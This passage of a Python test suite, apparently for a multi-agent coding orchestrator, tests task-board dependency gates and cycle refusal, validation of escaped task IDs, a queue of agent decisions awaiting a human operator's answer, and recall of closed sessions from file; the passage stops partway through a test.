def test_a_record_handed_in_closed_or_withdrawn_lands_as_a_task_nobody_has_touched(
    flag: str,
) -> None:
    """
    The close and the withdrawal are other arms' to write, as the state is. A
    record that says otherwise would land PENDING and be labelled closed or
    withdrawn on every surface that reads the flag.
    """
    store = Store()
    store.apply(spawn(ROOT))

    (settled,) = store.apply(_writer("w", 1.0, **{flag: True}))

    task = store.snapshot().tasks["w"]
    assert settled == TaskWriteSettled("d-w", None)
    assert task.state is TaskState.PENDING
    assert not (
        task.closed_by_operator
        or task.withdrawn
        or task.withdrawn_by_lead
        or task.withdrawal_edited
    )


def test_d2_no_freeze_at_claim_the_gate_stays_held_and_a_later_writer_is_reported_outstanding() -> (
    None
):
    """
    The lead's decision: claimability is decided at the claim and not taken
    back, and ``blocked_on`` answers honestly for the held gate.
    """
    store = _gated()
    (claim,) = store.apply(TaskClaimRequested(CHILD, request_id="k", task_id="gate"))
    assert isinstance(claim, ClaimSettled) and claim.task is not None

    store.apply(_writer("late", 5.0))
    gate = store.snapshot().tasks["gate"]

    assert gate.state is TaskState.CLAIMED and gate.claimed_by == CHILD
    assert _waits(store) == ("late",)
    assert store.snapshot().tasks["late"].is_claimable(store.snapshot().tasks)


def test_a_finished_gate_waits_on_nothing_and_a_writer_may_then_depend_on_it() -> None:
    store = _gated()
    store.apply(TaskClaimRequested(CHILD, request_id="k", task_id="gate"))
    store.apply(TaskCompleted(CHILD, "gate", at=5.0, result="reviewed"))

    (settled,) = store.apply(_writer("fix", 6.0, depends_on=("gate",)))

    assert settled == TaskWriteSettled("d-fix", None)
    assert _waits(store) == ()
    assert store.snapshot().tasks["fix"].is_claimable(store.snapshot().tasks)


@pytest.mark.parametrize("held", [False, True], ids=["pending gate", "claimed gate"])
def test_a_writer_declared_after_a_gate_that_waits_on_it_is_refused_with_the_cycle(
    held: bool,
) -> None:
    """
    Directly and through a task that writes nothing. A claimed gate counts: its
    holder can give it back, and it would then wait on the writer for good.
    """
    store = _gated(*((TaskClaimRequested(CHILD, request_id="k", task_id="gate"),) if held else ()))
    store.apply(
        TaskDeclared(Task(id="between", title="B", depends_on=("gate",), declared_at=2.0), ROOT)
    )
    before = store.snapshot().tasks

    (direct,) = store.apply(_writer("w", 3.0, depends_on=("gate",)))
    (through,) = store.apply(_writer("v", 4.0, depends_on=("between",)))

    assert direct == TaskWriteSettled("d-w", TaskRefusal.WOULD_CYCLE, cycle=("w", "gate", "w"))
    assert through == TaskWriteSettled(
        "d-v", TaskRefusal.WOULD_CYCLE, cycle=("v", "between", "gate", "v")
    )
    assert store.snapshot().tasks == before


def test_a_gate_declared_after_a_writer_that_already_names_it_is_refused_with_the_cycle() -> None:
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(_writer("w", 1.0, depends_on=("gate",)))
    before = store.snapshot().tasks

    (settled,) = store.apply(
        TaskDeclared(
            Task(id="gate", title="G", depends_on=(ALL_WRITERS,), declared_at=2.0), ROOT, "d-g"
        )
    )

    assert settled == TaskWriteSettled("d-g", TaskRefusal.WOULD_CYCLE, cycle=("gate", "w", "gate"))
    assert store.snapshot().tasks == before


def test_a_writer_sharing_a_gates_file_goes_first_and_is_not_queued_behind_the_gate() -> None:
    """
    The overlap edge would close a loop, so ``_already_behind`` leaves it out
    and says so, as it does for any task already waiting on the new one.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(
        TaskDeclared(
            Task(
                id="gate", title="G", depends_on=(ALL_WRITERS,), touches=("a.py",), declared_at=1.0
            ),
            ROOT,
        )
    )

    (settled,) = store.apply(_writer("w", 2.0, touches=("a.py",)))

    assert settled == TaskWriteSettled("d-w", None, already_behind=("gate",))
    assert store.snapshot().tasks["w"].depends_on == ()
    assert _waits(store) == ("w",)


def test_the_word_all_writers_is_refused_as_a_task_id() -> None:
    store = Store()
    store.apply(spawn(ROOT))

    (settled,) = store.apply(
        TaskDeclared(Task(id=ALL_WRITERS, title="X", touches=("a.py",)), ROOT, "d1")
    )

    assert settled == TaskWriteSettled("d1", TaskRefusal.RESERVED_ID)
    assert store.snapshot().tasks == {}


_ESCAPED_IDS = pytest.mark.parametrize(
    "task_id",
    ["fix-\x00", "fix-\udc80", "fix-\\u005cu0000", "fix-\\u0000", "fix-\\uD800"],
    ids=["nul", "surrogate", "printable escaped backslash", "printable nul", "upper-case hex"],
)


@_ESCAPED_IDS
def test_an_id_the_store_would_not_hold_as_sent_is_refused_and_nothing_lands(task_id: str) -> None:
    """
    For every emitter, not only the bus: the arm refuses it after ``_drawable``
    has rewritten it, and ``stored_as_sent`` answers alike on either side.
    """
    store = Store()
    store.apply(spawn(ROOT))

    (settled,) = store.apply(TaskDeclared(Task(id=task_id, title="X"), ROOT, "d1"))

    assert not stored_as_sent(task_id)
    assert settled == TaskWriteSettled("d1", TaskRefusal.ESCAPED_ID)
    assert store.snapshot().tasks == {}


_ESCAPED_DEPENDENCIES = pytest.mark.parametrize(
    "dep",
    ["base-\x00", "base-\udc80", "base-\\u005cu0000"],
    ids=["nul", "surrogate", "printable escaped backslash"],
)


@_ESCAPED_DEPENDENCIES
@pytest.mark.parametrize(
    "others",
    [(), ("base",), (ALL_WRITERS, "base")],
    ids=["alone", "beside a declared task", "beside all-writers"],
)
def test_a_dependency_no_task_could_be_declared_under_is_refused_and_nothing_lands(
    dep: str, others: tuple[str, ...]
) -> None:
    """
    Such an entry names a task whose declaration is refused (``ESCAPED_ID``),
    so the task naming it would wait for good. Refused in the arm, for every
    emitter, after ``_drawable`` has rewritten the entry.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(TaskDeclared(Task(id="base", title="B"), ROOT, "d0"))
    before = store.snapshot().tasks

    (settled,) = store.apply(
        TaskDeclared(Task(id="on-it", title="X", depends_on=(*others, dep)), ROOT, "d1")
    )

    assert not stored_as_sent(dep)
    assert settled == TaskWriteSettled("d1", TaskRefusal.ESCAPED_ID)
    assert store.snapshot().tasks == before


@pytest.mark.parametrize(
    "deps",
    [("base",), (ALL_WRITERS,), ("base-\\u1234",), ("base-\\x00",), ("base-\\",)],
    ids=["plain", "all-writers", "backslash u1234", "backslash x00", "trailing backslash"],
)
def test_a_dependency_with_no_escape_in_it_is_declared_as_sent(deps: tuple[str, ...]) -> None:
    store = Store()
    store.apply(spawn(ROOT))

    (settled,) = store.apply(TaskDeclared(Task(id="on-it", title="X", depends_on=deps), ROOT, "d1"))

    assert settled == TaskWriteSettled("d1", None)
    landed = store.snapshot().tasks["on-it"]
    assert landed.depends_on == tuple(d for d in deps if d != ALL_WRITERS)
    assert landed.after_all_writers is (ALL_WRITERS in deps)


@pytest.mark.parametrize("task_id", ["fix-1", "fix-\\u1234", "fix-\\x00", "fix-\\"])
def test_an_id_with_a_backslash_that_spells_no_escape_is_declared_as_sent(task_id: str) -> None:
    store = Store()
    store.apply(spawn(ROOT))

    (settled,) = store.apply(TaskDeclared(Task(id=task_id, title="X"), ROOT, "d1"))

    assert stored_as_sent(task_id)
    assert settled == TaskWriteSettled("d1", None)
    assert list(store.snapshot().tasks) == [task_id]


def test_a_restore_still_places_an_escaped_id_an_older_board_log_holds() -> None:
    """
    A log written before declarations were refused for it holds the id as the
    store held it, drawable already. The restore takes it as written and does
    not reinterpret it, and a dependency on it still finds it.
    """
    stored = "fix-\\u0000"
    logged = RestoredTask(
        id=stored,
        title="F",
        declared_by=ROOT,
        versions=(boardlog.TaskVersion(_wall(40.0), "", ROOT),),
    )
    waiting = RestoredTask(
        id="after",
        title="A",
        declared_by=ROOT,
        versions=(boardlog.TaskVersion(_wall(50.0), "", ROOT),),
        depends_on=(stored,),
    )
    store = Store()

    _restore(store, boardlog.Board(tasks=(logged, waiting), concerns=()))

    snap = store.snapshot()
    assert not stored_as_sent(stored)
    assert snap.restores["sess-1"].unplaced == ()
    assert sorted(snap.tasks) == ["after", stored]
    assert _waits(store, "after") == (stored,)


@pytest.mark.parametrize("gate", [True, False], ids=["a gate", "a task logged before the flag"])
def test_a_restored_task_keeps_whether_it_waits_on_every_writer(gate: bool) -> None:
    """
    A restore does not read the word: an older log's ``depends_on`` that names a
    task called "all-writers" stays a dependency on that task.
    """
    logged = RestoredTask(
        id="g",
        title="G",
        declared_by=ROOT,
        versions=(boardlog.TaskVersion(_wall(50.0), "", ROOT),),
        depends_on=() if gate else (ALL_WRITERS,),
        after_all_writers=gate,
    )
    writer = RestoredTask(
        id="w",
        title="W",
        declared_by=ROOT,
        versions=(boardlog.TaskVersion(_wall(40.0), "", ROOT),),
        touches=("a.py",),
    )
    store = Store()

    _restore(store, boardlog.Board(tasks=(logged, writer), concerns=()))

    snap = store.snapshot()
    assert snap.restores["sess-1"].unplaced == ()
    assert snap.tasks["g"].after_all_writers is gate
    assert _waits(store, "g") == (("w",) if gate else (ALL_WRITERS,))


def test_graph_queries_pick_up_a_gate_on_every_writer_with_no_change_of_their_own() -> None:
    """
    ``board.graph`` reads ``Task.blocked_on``: on a D1 board the gate is not
    ready, and why it is blocked names the writers.
    """
    from pptmstr.board.graph import ready, why_blocked

    store = _gated(*(_writer(f"w{n}", 2.0 + n) for n in range(1, 4)))
    store.apply(TaskClaimRequested(CHILD, request_id="k", task_id="w2"))
    snap = store.snapshot()

    assert {r.task_id for r in ready(snap, "sess-1")} == {"w1", "w3"}
    answer = why_blocked(snap, "sess-1", "gate")
    assert answer.verdict.value == "blocked"
    assert [root.id for root in answer.roots] == ["w1", "w2", "w3"]
    assert answer.roots[1].kind.value == "held"


# -- decisions awaiting the operator ---------------------------------------------


def _decision(did: str = "d-1", **fields: Any) -> Decision:
    base: dict[str, Any] = dict(
        id=did,
        asker=CHILD,
        question="ship with the old schema?",
        blocks=(),
        if_unanswered="I carry on with the old one",
        evidence="3 of 40 rows fail the new check",
        recommendation="keep the old schema this release",
        standing=Standing.TAKEN,
        reversible=True,
        raised_at=0.0,
    )
    return Decision(**{**base, **fields})


def _deciding() -> Store:
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    store.apply(spawn(OTHER))
    return store


def test_a_raised_decision_is_filed_as_written_and_the_asker_is_told() -> None:
    store = _deciding()

    (told,) = store.apply(DecisionRaised(CHILD, _decision(), request_id="k1"), now=5.0)

    assert told == DecisionSettled(request_id="k1", refusal=None)
    assert store.snapshot().decisions["d-1"] == _decision(raised_at=5.0)
    assert store.snapshot().decisions_of(CHILD) == (_decision(raised_at=5.0),)
    assert store.snapshot().decisions_of(ROOT) == ()


def test_a_decision_cannot_arrive_answered_delivered_or_under_another_agents_name() -> None:
    """
    The arm writes what only arms may write and does not read it off the record:
    the hazard is a handler, or anything else that builds the intent, passing a
    record that is already answered.
    """
    store = _deciding()
    forged = _decision(
        asker=ROOT,
        raised_at=-400.0,
        outcome=Answered("yes, do it", at=1.0),
        first_delivered_at=2.0,
    )

    store.apply(DecisionRaised(CHILD, forged, at=5.0), now=9.0)

    landed = store.snapshot().decisions["d-1"]
    assert landed.asker == CHILD
    assert landed.raised_at == 5.0
    assert landed.outcome is None and landed.answer is None and landed.answered_at is None
    assert landed.first_delivered_at is None
    assert [o.key for o in store.snapshot().needs_you] == ["decision:d-1"]


def test_a_second_raise_under_an_id_that_exists_replaces_nothing() -> None:
    """Else a re-raise rewrites the question under an answer the operator gave."""
    store = _deciding()
    store.apply(DecisionRaised(CHILD, _decision()), now=5.0)
    store.apply(DecisionAnswered("d-1", "keep the old one"), now=6.0)
    answered = store.snapshot().decisions["d-1"]

    (told,) = store.apply(
        DecisionRaised(CHILD, _decision(question="may I delete the table?"), request_id="k2"),
        now=7.0,
    )

    assert told == DecisionSettled(request_id="k2", refusal=DecisionRefusal.ALREADY_RAISED)
    assert store.snapshot().decisions["d-1"] is answered
    assert store.snapshot().needs_you == ()


def test_only_an_intent_that_names_no_node_answers_a_decision() -> None:
    store = _deciding()
    store.apply(DecisionRaised(CHILD, _decision()), now=5.0)
    before = store.snapshot()

    for agent in (CHILD, ROOT, OTHER, ("sess-9", "never-seen")):
        store.apply(DecisionAnswered("d-1", "yes", node_id=agent), now=6.0)
        store.apply(DecisionDismissed("d-1", node_id=agent), now=6.0)
        assert store.snapshot() is before, agent

    store.apply(DecisionAnswered("d-1", " yes \n", at=6.5), now=7.0)

    assert store.snapshot().decisions["d-1"].outcome == Answered(" yes \n", at=6.5)
    assert store.snapshot().decisions["d-1"].answered_at == 6.5
    assert store.snapshot().needs_you == ()


def test_an_ended_decision_stays_as_it_ended_whoever_asks() -> None:
    store = _deciding()
    store.apply(DecisionRaised(CHILD, _decision()), now=5.0)
    store.apply(DecisionAnswered("d-1", "first"), now=6.0)
    answered = store.snapshot()

    store.apply(DecisionAnswered("d-1", "second"), now=7.0)
    store.apply(DecisionDismissed("d-1"), now=7.0)
    assert store.snapshot() is answered
    (told,) = store.apply(DecisionWithdrawn(CHILD, "d-1", request_id="k"), now=8.0)

    assert told == DecisionSettled(request_id="k", refusal=DecisionRefusal.ALREADY_ENDED)
    assert store.snapshot().decisions["d-1"].answer == "first"


def test_a_dismissal_records_no_answer() -> None:
    store = _deciding()
    store.apply(DecisionRaised(CHILD, _decision()), now=5.0)

    store.apply(DecisionDismissed("d-1"), now=6.0)

    landed = store.snapshot().decisions["d-1"]
    assert landed.outcome == Dismissed(at=6.0)
    assert landed.answer is None and landed.answered_at is None and not landed.is_open
    assert store.snapshot().needs_you == ()


def test_only_its_asker_withdraws_a_decision_and_each_refusal_says_which_mistake() -> None:
    store = _deciding()
    store.apply(DecisionRaised(CHILD, _decision()), now=5.0)
    held = store.snapshot().decisions["d-1"]

    (not_mine,) = store.apply(DecisionWithdrawn(ROOT, "d-1", request_id="a"), now=6.0)
    (elsewhere,) = store.apply(DecisionWithdrawn(OTHER, "d-1", request_id="b"), now=6.0)
    (mistyped,) = store.apply(DecisionWithdrawn(CHILD, "d-l", request_id="c"), now=6.0)

    assert not_mine == DecisionSettled("a", DecisionRefusal.NOT_THE_ASKER)
    assert elsewhere == DecisionSettled("b", DecisionRefusal.NOT_THE_ASKER)
    assert mistyped == DecisionSettled("c", DecisionRefusal.NO_SUCH_DECISION)
    assert store.snapshot().decisions["d-1"] is held
    assert len(store.snapshot().needs_you) == 1

    (done,) = store.apply(DecisionWithdrawn(CHILD, "d-1", request_id="d"), now=7.0)

    assert done == DecisionSettled("d", None)
    landed = store.snapshot().decisions["d-1"]
    assert landed.outcome == Withdrawn(at=7.0) and landed.answer is None
    assert store.snapshot().needs_you == ()


def _worker(n: int) -> NodeId:
    return ("sess-1", f"worker-{n}")


def test_an_agent_at_its_own_cap_is_refused_and_nobody_elses_allowance_is_spent() -> None:
    """
    The hazard: one worker fills an allowance its lead shares, and the lead --
    which has none of its own to withdraw and no lead to pass the question to
    -- is shut out. So the worker is refused at its own cap and the lead, the
    sibling and another session are each still let in.
    """
    store = _deciding()
    sibling = _worker(2)
    store.apply(spawn(sibling, ROOT))
    for n in range(MAX_OPEN_DECISIONS_PER_ASKER):
        store.apply(DecisionRaised(CHILD, _decision(f"d-{n}")), now=5.0)

    (over,) = store.apply(DecisionRaised(CHILD, _decision("d-over"), request_id="k"), now=6.0)
    (retry,) = store.apply(DecisionRaised(CHILD, _decision("d-0"), request_id="r"), now=6.0)
    (lead,) = store.apply(DecisionRaised(ROOT, _decision("d-lead"), request_id="l"), now=6.0)
    (beside,) = store.apply(DecisionRaised(sibling, _decision("d-sib"), request_id="s"), now=6.0)
    (apart,) = store.apply(DecisionRaised(OTHER, _decision("d-oth"), request_id="o"), now=6.0)

    assert over == DecisionSettled("k", DecisionRefusal.TOO_MANY_OPEN)
    assert retry == DecisionSettled("r", DecisionRefusal.ALREADY_RAISED), "not 'full'"
    assert lead == DecisionSettled("l", None)
    assert beside == DecisionSettled("s", None)
    assert apart == DecisionSettled("o", None)
    assert "d-over" not in store.snapshot().decisions

    store.apply(DecisionWithdrawn(CHILD, "d-3"), now=7.0)
    (freed,) = store.apply(DecisionRaised(CHILD, _decision("d-over"), request_id="k2"), now=8.0)
    assert freed == DecisionSettled("k2", None)


def _three_full_workers() -> Store:
    """A session whose sub-agents hold their shared allowance exactly."""
    assert MAX_OPEN_SUBAGENT_DECISIONS == 3 * MAX_OPEN_DECISIONS_PER_ASKER
    store = _deciding()
    for w in range(3):
        store.apply(spawn(_worker(w), ROOT))
        for n in range(MAX_OPEN_DECISIONS_PER_ASKER):
            store.apply(DecisionRaised(_worker(w), _decision(f"d-{w}-{n}")), now=5.0)
    return store


def test_the_sub_agents_shared_allowance_never_turns_the_root_away() -> None:
    store = _three_full_workers()
    store.apply(spawn(_worker(9), ROOT))

    (fourth,) = store.apply(DecisionRaised(_worker(9), _decision("d-9"), request_id="a"), now=6.0)
    (child,) = store.apply(DecisionRaised(CHILD, _decision("d-c"), request_id="b"), now=6.0)
    assert fourth == DecisionSettled("a", DecisionRefusal.SESSION_FULL)
    assert child == DecisionSettled("b", DecisionRefusal.SESSION_FULL)

    for n in range(MAX_OPEN_DECISIONS_PER_ASKER):
        (lead,) = store.apply(
            DecisionRaised(ROOT, _decision(f"d-lead-{n}"), request_id=f"l{n}"), now=7.0
        )
        assert lead == DecisionSettled(f"l{n}", None), n
    (own,) = store.apply(DecisionRaised(ROOT, _decision("d-lead-x"), request_id="x"), now=8.0)
    assert own == DecisionSettled("x", DecisionRefusal.TOO_MANY_OPEN), "its own, and only its own"

    # The root's eight are not in the sub-agents' count either: one withdrawal
    # by a worker lets one worker in.
    store.apply(DecisionWithdrawn(_worker(0), "d-0-0"), now=9.0)
    (now_in,) = store.apply(DecisionRaised(CHILD, _decision("d-c"), request_id="c"), now=9.0)
    assert now_in == DecisionSettled("c", None)


@pytest.mark.parametrize(
    ("ending", "frees"),
    [
        (AgentFinished(_worker(0), AgentState.DONE, ended_at=6.0), True),
        (AgentFinished(_worker(0), AgentState.CANCELLED, ended_at=6.0), True),
        (AgentFinished(_worker(0), AgentState.FAILED, ended_at=6.0, error="x"), True),
        (StateChanged(_worker(0), AgentState.AWAITING_INPUT), False),
        (StateChanged(_worker(0), AgentState.THINKING), False),
    ],
)
def test_a_finished_askers_open_decisions_do_not_count_against_the_others(
    ending: Intent, frees: bool
) -> None:
    """
    Only the operator closes a finished worker's decisions. Counted, eight of
    them would refuse every agent still working until somebody dismissed each
    by hand -- and in a session nobody is watching, for good. An agent that has
    only ended its turn can still withdraw, so its own still count.
    """
    store = _three_full_workers()
    store.apply(ending, now=6.0)

    (told,) = store.apply(DecisionRaised(CHILD, _decision("d-c"), request_id="k"), now=7.0)

    assert told == DecisionSettled("k", None if frees else DecisionRefusal.SESSION_FULL)
    # Still the operator's to answer or dismiss, whoever it stopped counting for.
    still = [
        o for o in store.snapshot().needs_you if o.kind.value == "decision" and o.node == _worker(0)
    ]
    assert len(still) == MAX_OPEN_DECISIONS_PER_ASKER


def test_a_decision_blocks_only_tasks_that_are_on_its_askers_board() -> None:
    """
    The queue row says "blocks t-4" in the queue's own voice, so the id has to
    be a task that is there: on the asker's board, not another session's, and
    not a word that is no task at all.
    """
    store = _deciding()
    store.apply(TaskDeclared(Task(id="t-4", title="x", declared_at=1.0), node_id=ROOT))
    store.apply(TaskDeclared(Task(id="t-other", title="x", declared_at=1.0), node_id=OTHER))

    def raised(did: str, *blocks: str) -> object:
        (told,) = store.apply(
            DecisionRaised(CHILD, _decision(did, blocks=blocks), request_id=did), now=5.0
        )
        return told

    assert raised("d-a", "t-4") == DecisionSettled("d-a", None)
    assert raised("d-b") == DecisionSettled("d-b", None)
    assert raised("d-c", "t-4", "t-nowhere") == DecisionSettled("d-c", DecisionRefusal.UNKNOWN_TASK)
    assert raised("d-d", "t-other") == DecisionSettled("d-d", DecisionRefusal.UNKNOWN_TASK)
    assert raised("d-e", "does not hold up t-4") == DecisionSettled(
        "d-e", DecisionRefusal.UNKNOWN_TASK
    )
    assert set(store.snapshot().decisions) == {"d-a", "d-b"}
    assert store.snapshot().decisions["d-a"].blocks == ("t-4",)


def test_an_answer_past_the_bound_is_not_applied_and_is_not_cut_to_fit() -> None:
    """
    An answer too long for ``read_decisions`` to return whole is one its asker
    can never read, and one cut to fit is no longer what the operator typed. So
    it is not taken, the decision stays in the queue, and the answer at the
    bound exactly is stored whole.
    """
    store = _deciding()
    store.apply(DecisionRaised(CHILD, _decision()), now=5.0)
    before = store.snapshot()

    store.apply(DecisionAnswered("d-1", "x" * (MAX_ANSWER_CHARS + 1)), now=6.0)

    assert store.snapshot() is before
    assert [o.key for o in store.snapshot().needs_you] == ["decision:d-1"]

    at_the_bound = "y" * (MAX_ANSWER_CHARS - 1) + "\n"
    store.apply(DecisionAnswered("d-1", at_the_bound), now=7.0)
    assert store.snapshot().decisions["d-1"].answer == at_the_bound
    assert store.snapshot().needs_you == ()


def test_a_read_shows_an_agent_its_own_and_the_root_its_whole_session() -> None:
    store = _deciding()
    store.apply(DecisionRaised(CHILD, _decision("d-1")), now=5.0)
    store.apply(DecisionRaised(CHILD, _decision("d-2")), now=6.0)
    store.apply(DecisionRaised(ROOT, _decision("d-leads")), now=8.0)
    store.apply(DecisionRaised(OTHER, _decision("d-elsewhere")), now=8.5)
    store.apply(DecisionAnswered("d-1", "for the child"), now=9.0)
    store.apply(DecisionAnswered("d-leads", "for the lead"), now=9.0)

    def read(who: NodeId, wanted: str | None = None) -> list[str]:
        (told,) = store.apply(DecisionsRead(who, "r", at=10.0, decision_id=wanted), now=10.0)
        assert isinstance(told, DecisionsDelivered) and told.decisions is not None
        return [d.id for d in told.decisions]

    assert read(CHILD) == ["d-1", "d-2"]
    assert read(ROOT) == ["d-1", "d-2", "d-leads"]
    assert read(OTHER) == ["d-elsewhere"]
    assert read(("sess-1", "never-raised")) == []
    # Naming one does not narrow or widen what the reader is shown.
    assert read(CHILD, "d-leads") == ["d-1", "d-2"]


def test_an_answer_is_recorded_as_read_only_by_its_askers_read_of_that_decision() -> None:
    """
    ``first_delivered_at`` is what the pane tells the operator about whether
    their answer was read. The reads that must not set it: a list, which shows
    no answer; the asker naming a different decision; the root reading its
    worker's; and anybody else naming it. Then the asker's own read sets it
    once, and the answer is in the reply to every read after.
    """
    store = _deciding()
    for did in ("d-1", "d-2", "d-3"):
        store.apply(DecisionRaised(CHILD, _decision(did)), now=5.0)
    store.apply(DecisionAnswered("d-1", "yes"), now=6.0)
    store.apply(DecisionAnswered("d-2", "no"), now=6.0)
    store.apply(DecisionDismissed("d-3"), now=6.0)

    def stamps() -> list[float | None]:
        held = store.snapshot().decisions
        return [held[did].first_delivered_at for did in ("d-1", "d-2", "d-3")]

    for reader, wanted in (
        (CHILD, None),
        (CHILD, "d-typo"),
        (ROOT, None),
        (ROOT, "d-1"),
        (OTHER, "d-1"),
        (("sess-1", "agent-b"), "d-1"),
    ):
        store.apply(DecisionsRead(reader, "r", at=10.0, decision_id=wanted), now=10.0)
        assert stamps() == [None, None, None], (reader, wanted)

    (first,) = store.apply(DecisionsRead(CHILD, "r1", at=20.0, decision_id="d-1"), now=20.0)
    assert stamps() == [20.0, None, None], "the one it named, not every ended one"
    (second,) = store.apply(DecisionsRead(CHILD, "r2", at=30.0, decision_id="d-1"), now=30.0)
    assert stamps() == [20.0, None, None], "set once"
    store.apply(DecisionsRead(CHILD, "r3", at=40.0, decision_id="d-3"), now=40.0)
    assert stamps() == [20.0, None, 40.0], "a dismissal is read the same way"

    # The reply is the records as they stood before this read was marked.
    assert isinstance(first, DecisionsDelivered) and first.decisions is not None
    assert isinstance(second, DecisionsDelivered) and second.decisions is not None
    assert first.decisions[0].first_delivered_at is None and first.decisions[0].answer == "yes"
    assert second.decisions[0].first_delivered_at == 20.0 and second.decisions[0].answer == "yes"


def test_a_read_changes_nothing_but_the_delivery_stamp() -> None:
    store = _deciding()
    store.apply(DecisionRaised(CHILD, _decision()), now=5.0)
    store.apply(DecisionAnswered("d-1", "yes"), now=6.0)
    answered = store.snapshot().decisions["d-1"]

    store.apply(DecisionsRead(CHILD, "r1", at=10.0, decision_id="d-1"), now=10.0)

    assert store.snapshot().decisions["d-1"] == dataclasses.replace(
        answered, first_delivered_at=10.0
    )


def test_a_snapshot_with_no_open_decision_pays_nothing_for_the_projection() -> None:
    """``_owing_decisions`` hands back the snapshot it was given."""
    from pptmstr.store.owing import _owing_decisions

    world = dataclasses.replace(
        Snapshot.empty(), decisions={"d-1": _decision(outcome=Dismissed(1.0))}
    )

    assert _owing_decisions(world) is world


# -- a session recalled from its file, and a session off the fleet ------------------

CLOSED = "sess-closed"
CLOSED_ROOT: NodeId = (CLOSED, None)
CLOSED_CHILD: NodeId = (CLOSED, "agent-c")

_FROM_FILE = Recalled(
    transcript=TranscriptPresence.PRESENT,
    created_at=1_760_000_000.0,
    last_active=1_760_003_600.0,
    ended_how=EndedHow.FAILED,
    policy=Policy.AUTONOMOUS,
    contained=True,
    cost_usd=1.25,
    error="the API said no",
)


def recall(session_id: str = CLOSED, recalled: Recalled = _FROM_FILE) -> SessionRecalled:
    return SessionRecalled(
        session_id=session_id,
        task="the first thing it was asked",
        model="claude-opus-5",
        recalled=recalled,
        cwd="/w/project",
        session_base="/w/project",
        template="team",
        brief="/briefs/sess-closed",
    )


def _closed_session(store: Store, root: NodeId, *children: NodeId) -> None:
    """A session this process ran and somebody closed: every node of it DONE."""
    store.apply(spawn(root), now=1.0)
    for child in children:
        store.apply(spawn(child, root), now=2.0)
        store.apply(AgentFinished(child, AgentState.DONE, ended_at=3.0), now=3.0)
    store.apply(AgentFinished(root, AgentState.DONE, ended_at=4.0), now=4.0)


def _detach(store: Store, session_id: str) -> DetachRefusal | None:
    (answer,) = store.apply(SessionDetached(session_id, request_id="rq-1"))
    assert isinstance(answer, SessionDetachSettled)
    assert (answer.request_id, answer.session_id) == ("rq-1", session_id)
    return answer.refusal


def test_a_recalled_record_holds_what_the_file_said_and_nothing_this_process_measured() -> None:
    store = Store()
    store.apply(recall(), now=500.0)

    rec = store.snapshot().nodes[CLOSED_ROOT]
    assert rec.recalled is _FROM_FILE
    assert (rec.task, rec.model) == ("the first thing it was asked", "claude-opus-5")
    assert (rec.cwd, rec.session_base) == ("/w/project", "/w/project")
    assert (rec.template, rec.brief) == ("team", "/briefs/sess-closed")
    assert rec.parent is None and rec.depth == 0
    # No instant of this process's clock, though one was at hand: the file's
    # times are wall-clock and stay in ``recalled``.
    assert (rec.started_at, rec.ended_at, rec.state_since) == (0.0, None, 0.0)
    assert rec.usage == UsageRollup() and rec.context is None and rec.error is None
    assert rec.transcript.published_length == 0
    # The rung a reader may show is the file's, not the field's default.
    assert rec.policy is Policy.STRICT and rec.granted_policy is Policy.AUTONOMOUS


def test_a_session_that_had_failed_is_recalled_owing_nothing_and_idle() -> None:
    store = Store()
    store.apply(recall(), now=500.0)

    snap = store.snapshot()
    assert _FROM_FILE.ended_how is EndedHow.FAILED
    assert snap.nodes[CLOSED_ROOT].state is AgentState.DONE
    assert snap.needs_you == () and not snap.any_active


@pytest.mark.parametrize("held", [CLOSED_ROOT, CLOSED_CHILD], ids=["the root", "a sub-agent"])
def test_a_recall_never_replaces_a_record_of_the_session(held: NodeId) -> None:
    """
    A recall is read off the frame, so it can land after the session was
    launched here. Whatever the store has under the id stands: the root, or a
    sub-agent that reached the store before its root did.
    """
    store = Store()
    store.apply(spawn(held, at=7.0), now=7.0)
    store.apply(StateChanged(held, AgentState.THINKING), now=8.0)
    before = store.snapshot()

    assert store.apply(recall(), now=9.0) == ()

    assert store.snapshot() is before
    assert before.nodes[held].recalled is None and before.nodes[held].state.is_active


def test_a_recall_never_replaces_a_session_that_ended_in_this_process() -> None:
    store = Store()
    _closed_session(store, CLOSED_ROOT)
    before = store.snapshot()

    store.apply(recall(), now=9.0)

    assert store.snapshot() is before
    assert before.nodes[CLOSED_ROOT].recalled is None and before.nodes[CLOSED_ROOT].ended_at == 4.0


def test_a_second_recall_of_one_session_changes_nothing() -> None:
    store = Store()
    store.apply(recall(), now=1.0)
    before = store.snapshot()

    store.apply(recall(recalled=Recalled(ended_how=EndedHow.CLOSED)), now=2.0)

    assert store.snapshot() is before


_RUN_REPORTS_ABOUT_A_NODE: tuple[Intent, ...] = (
    StateChanged(CLOSED_ROOT, AgentState.THINKING, topic="working"),
    StateChanged(CLOSED_ROOT, AgentState.AWAITING_INPUT),
    SubagentProgress(CLOSED_ROOT, "working"),
    SubagentDelivered(CLOSED_ROOT, "an answer"),
    TopicChanged(CLOSED_ROOT, "reading"),
    UsageAccrued(CLOSED_ROOT, UsageRollup(input_tokens=10, total_cost_usd=0.5)),
    ContextPolled(CLOSED_ROOT, ctx(10)),
    ConnectorsPolled(CLOSED_ROOT, (ConnectorReading("slack", "connected", None, 3.0),), 3.0),
    ConnectorCallEnded(CLOSED_ROOT, ConnectorCall("slack", False, "upstream 503", 3.0)),
    EffortApplied(CLOSED_ROOT, "high"),
    ModelReported(CLOSED_ROOT, "claude-opus-5-5"),
    CompactionObserved(CLOSED_ROOT, 3.0, "auto"),
    AgentFinished(CLOSED_ROOT, AgentState.FAILED, ended_at=3.0, error="died"),
    AgentFinished(CLOSED_ROOT, AgentState.CANCELLED, ended_at=3.0),
    AgentResumed(CLOSED_ROOT, at=3.0),
)


def test_every_run_report_has_a_case_in_the_test_below() -> None:
    from pptmstr import store as store_module

    assert {type(i) for i in _RUN_REPORTS_ABOUT_A_NODE} == set(store_module._RUN_REPORTS)


@pytest.mark.parametrize("report", _RUN_REPORTS_ABOUT_A_NODE, ids=lambda i: f"{type(i).__name__}")
def test_what_a_run_says_of_its_node_never_lands_on_a_recalled_record(report: Intent) -> None:
    """
    No run in this process stands behind a recalled record, so a report of
    where it is, what it spent or how it ended is not about it. Applied, each of
    these would put something this process appears to have measured on a card
    whose whole statement is that it measured nothing -- and the failure and the
    resume would make a session with no process owe a row or look live.
    """
    store = Store()
